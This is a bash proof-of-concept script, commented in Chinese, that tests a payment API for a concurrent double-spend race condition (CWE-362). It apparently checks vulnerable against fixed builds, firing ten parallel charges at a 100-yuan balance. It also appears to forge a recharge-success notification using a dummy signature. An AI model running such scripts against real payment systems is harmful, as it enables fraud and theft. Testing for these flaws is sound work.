#!/usr/bin/env bash
# V4 并发双花（CWE-362）
# 攻击思路：把余额调到 100.00 元，然后用 10 个一次性付款码并发扣款，每笔 100.00 元。
# 判据：vuln 多笔成功、余额为负；fixed 只有 1 笔成功，其余 409。
set -u
cd "$(dirname "$0")" || exit 1
. ./lib.sh

N="${N:-10}"
AMT=10000   # 每笔 100.00 元
TARGET=10000 # 目标余额 100.00 元

echo "== V4 并发双花（${N} 并发 × 100.00 元）=="
hr
login >/dev/null
CARD=$(ensure_card)
echo "卡号       : $CARD"

scan() { # $1=金额分
  local code ono sign
  code=$(curl -s "$BASE/api/cards/$CARD/pay-code" -H "Authorization: Bearer $TOKEN" | json_get payCode)
  ono="V4ADJ$(date +%s)$RANDOM"
  sign=$(sign_header_terminal 1 T0001 "$ono" "$1" 1)
  curl -s -X POST "$BASE/api/merchant/pay/main-scan" \
    -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
    -H "X-Term-Sign: $sign" \
    -d "{\"payCode\":\"$code\",\"amountCent\":$1,\"terminalNo\":\"T0001\",\"orderNo\":\"$ono\"}"
}

# 1) 把余额调到恰好 100.00 元
B=$(balance_of "$CARD")
echo "当前余额   : $(yuan "$B") 元"
if [ "$B" -lt "$TARGET" ]; then
  DIFF=$((TARGET - B))
  curl -s -X POST "$BASE/api/recharge/orders" -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"cardNo\":\"$CARD\",\"amountCent\":$DIFF,\"channelCode\":\"WECHAT\"}" >/tmp/v4_order.json
  RNO=$(json_get rechargeNo < /tmp/v4_order.json)
  curl -s -X POST "$BASE/api/channel/notify/recharge" -H "Content-Type: application/json" \
    -H "X-Channel-Sign: sign=x" \
    -d "{\"rechargeNo\":\"$RNO\",\"channelTxnNo\":\"V4ADJ-$RANDOM\",\"amountCent\":$DIFF,\"status\":\"SUCCESS\",\"channelCode\":\"WECHAT\"}" >/dev/null
elif [ "$B" -gt "$TARGET" ]; then
  DIFF=$((B - TARGET))
  scan "$DIFF" >/dev/null
fi

BEFORE=$(balance_of "$CARD")
echo "开打前余额 : $(yuan "$BEFORE") 元（目标 100.00 元）"
hr

# 2) 先并发取 N 个付款码，再并发扣款
CODES=()
for i in $(seq 1 "$N"); do
  CODES+=("$(curl -s "$BASE/api/cards/$CARD/pay-code" -H "Authorization: Bearer $TOKEN" | json_get payCode)")
done

for i in $(seq 1 "$N"); do
  ( ono="V4C$(date +%s)$i$RANDOM"
    sign=$(sign_header_terminal 1 T0001 "$ono" "$AMT" 1)
    curl -s -X POST "$BASE/api/merchant/pay/main-scan" \
      -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
      -H "X-Term-Sign: $sign" \
      -d "{\"payCode\":\"${CODES[$((i-1))]}\",\"amountCent\":$AMT,\"terminalNo\":\"T0001\",\"orderNo\":\"$ono\"}" \
      > "/tmp/v4_r$i.json" ) &
done
wait

OK=0
FAIL=0
for i in $(seq 1 "$N"); do
  if grep -q '"status":"PAID"' "/tmp/v4_r$i.json" 2>/dev/null; then
    OK=$((OK + 1))
  else
    FAIL=$((FAIL + 1))
  fi
done

AFTER=$(balance_of "$CARD")
hr
echo "并发请求     : $N"
echo "扣款成功     : $OK 笔"
echo "扣款失败     : $FAIL 笔"
echo "开打前余额   : $(yuan "$BEFORE") 元"
echo "结束后余额   : $(yuan "$AFTER") 元"
echo "成功扣款合计 : $(yuan $((OK * AMT))) 元"
if [ "$OK" -gt 1 ]; then
  echo ">>> 结论：漏洞存在。余额只够 1 笔，却成功扣款 $OK 笔，账户被透支 $(yuan $((OK * AMT - BEFORE))) 元。"
else
  echo ">>> 结论：已修复。条件更新保证只有 1 笔成功。"
fi